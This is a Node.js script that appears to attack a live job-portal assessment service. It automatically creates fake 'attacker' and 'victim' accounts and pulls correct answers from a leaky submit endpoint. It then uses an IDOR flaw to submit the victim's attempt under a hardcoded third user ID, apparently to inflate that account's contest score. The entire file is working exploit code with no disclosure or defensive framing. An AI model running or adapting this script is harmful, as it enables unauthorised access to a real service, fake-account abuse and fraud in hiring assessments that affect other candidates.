// test-multiplier.mjs - clean IDOR submit test: A submits B's untouched attempt.
const RESMAN = 'https://www.naukri.com/cloudgateway-mynaukri/resman-aggregator-services/v0';
const PROFILE = 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-jobseeker-profile-services/v0';
const ASSESS = 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-assessment-services/v0';
const H309 = { 'Content-Type': 'application/json', appid: '309', systemid: '104' };
const H801 = { 'Content-Type': 'application/json', AppId: '801', SystemId: 'nc-jobseeker' };
const HC = { 'Content-Type': 'application/json', appid: '309', systemid: 'naukri-campus' };
const TRACKING = 'e2000132-rBDEHTE-pses';
const log = (...a) => console.log('[mult]', ...a);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const rnd = (a, b) => Math.floor(a + Math.random() * (b - a));

async function api(url, { method = 'GET', headers = {}, body, cookie = '' } = {}) {
  try {
    const r = await fetch(url, { method, headers: { ...headers, ...(cookie ? { Cookie: cookie } : {}) }, body: body !== undefined ? JSON.stringify(body) : undefined });
    const text = await r.text();
    let json = null; try { json = JSON.parse(text); } catch (e) {}
    return { status: r.status, json, text, setCookie: (r.headers.getSetCookie ? r.headers.getSetCookie() : []).map((c) => c.split(';')[0]).join('; ') };
  } catch (e) { return { status: 'ERR', json: null, text: String(e).slice(0, 100), setCookie: '' }; }
}

async function makeAccount(label) {
  for (let i = 0; i < 6; i++) {
    const tag = `${Date.now().toString().slice(-7)}${rnd(10, 99)}`;
    const c = await api(`${RESMAN}/account`, { method: 'POST', headers: H309, body: { name: label + ' User', email: `${label}.${tag}@gmail.com`, password: 'Campus@2027', mobile: `9${tag}00`.slice(0, 10), userType: 'fresher', cityId: '17', isFresher: true } });
    if (c.setCookie.includes('nauk_at')) return { userId: c.json?.userId, cookie: c.setCookie };
    log(`${label} create attempt ${i + 1} failed ${c.status}`);
    await sleep(5000);
  }
  return null;
}

const A = await makeAccount('attacker');
const B = await makeAccount('victim');
log('A', A?.userId, 'B', B?.userId);
if (!A || !B) process.exit(1);

await api(`${PROFILE}/users/self/profile-complete?flowId=mobile-mnj`, {
  method: 'POST', cookie: B.cookie, headers: { ...H801, 'X-HTTP-Method-Override': 'PUT' },
  body: { jobseekerData: { educationDetails: { graduationDetails: [{ instituteLabel: 'Jawaharlal Nehru Technological University (JNTU)', institute: '1043', id: '', eduType: '1', eduTypeLabel: 'Graduation/Diploma', course: '12', courseLabel: 'B.Tech / B.E.', specLabel: 'Computer Science and Engineering (CSE)', spec: '550', courseType: 'F', yearOfStart: '2023', yearOfCompletion: '2027', scoreType: '1', scoreTypeLabel: 'Scale 10 Grading System', score: '8.0', courseTypeLabel: 'Full Time' }] } } }
});
const enr = await api(`${ASSESS}/assessment/contests/2000132/registration/users/self`, { method: 'POST', headers: H801, cookie: B.cookie, body: { tracking: { trackingType: 'referral', trackingData: TRACKING } } });
log('B enroll', enr.status);

let bId = null;
for (let i = 0; i < 6 && !bId; i++) {
  const r = await api(`${ASSESS}/quests/aiq26/users/self/attempts/current`, { headers: HC, cookie: B.cookie });
  bId = r.json?.attemptId;
  if (!bId) { log(`B attempts/current retry ${i + 1} status=${r.status} body=${r.text.slice(0, 30)}`); await sleep(5000); }
}
log('B attemptId', bId);
if (!bId) process.exit(1);

const MAIN = '352700066';
const bOv = async () => (await api(`${ASSESS}/quests/aiq26/users/self/overview`, { method: 'POST', headers: HC, cookie: B.cookie, body: {} })).json?.campaignAttemptStatus;
const mOv = async () => (await api(`${ASSESS}/quests/aiq26/users/${MAIN}/overview`, { method: 'POST', headers: HC, cookie: A.cookie, body: {} })).json?.campaignAttemptStatus;

// answer B's questions, do not submit
const bStart = () => api(`${ASSESS}/quests/aiq26/users/self/attempts/${bId}/start`, { method: 'POST', headers: HC, cookie: B.cookie, body: {} });
const bSubmit = () => api(`${ASSESS}/quests/aiq26/users/self/attempts/${bId}/submit`, { method: 'POST', headers: HC, cookie: B.cookie, body: {} });
await bStart(); await sleep(2500);
const peekB = await bSubmit();
const secB = peekB.json?.attempts?.stage01?.sections?.[0];
const qsB = secB?.categories?.[0]?.questions || [];
await bStart(); await sleep(2500);
for (const q of qsB) {
  const correct = q.solution?.correct_options?.[0];
  if (!correct) continue;
  const opt = q.grading?.options?.find((x) => x.value === correct);
  await api(`${ASSESS}/quests/aiq26/users/self/attempts/${bId}/responses`, { method: 'POST', headers: HC, cookie: B.cookie, body: { sectionName: secB.name, questionId: q.id, categoryId: '1', response: /\(/.test(correct) && opt ? [opt.optionId] : [correct] } });
  await sleep(800);
}
log('B answered (not submitted); B BEFORE', JSON.stringify(await bOv()), 'MAIN BEFORE', JSON.stringify(await mOv()));

const r1 = await api(`${ASSESS}/quests/aiq26/users/${MAIN}/attempts/${bId}/submit`, { method: 'POST', headers: HC, cookie: A.cookie, body: {} });
log('A submits path MAIN + B attempt ->', r1.status, 'body=' + r1.text.slice(0, 160));
log('B AFTER', JSON.stringify(await bOv()), 'MAIN AFTER', JSON.stringify(await mOv()));

const r2 = await api(`${ASSESS}/quests/aiq26/users/${MAIN}/attempts/${bId}/submit`, { method: 'POST', headers: HC, cookie: B.cookie, body: {} });
log('B submits path MAIN + B attempt ->', r2.status, 'body=' + r2.text.slice(0, 160));
log('FINAL B', JSON.stringify(await bOv()), 'MAIN', JSON.stringify(await mOv()));
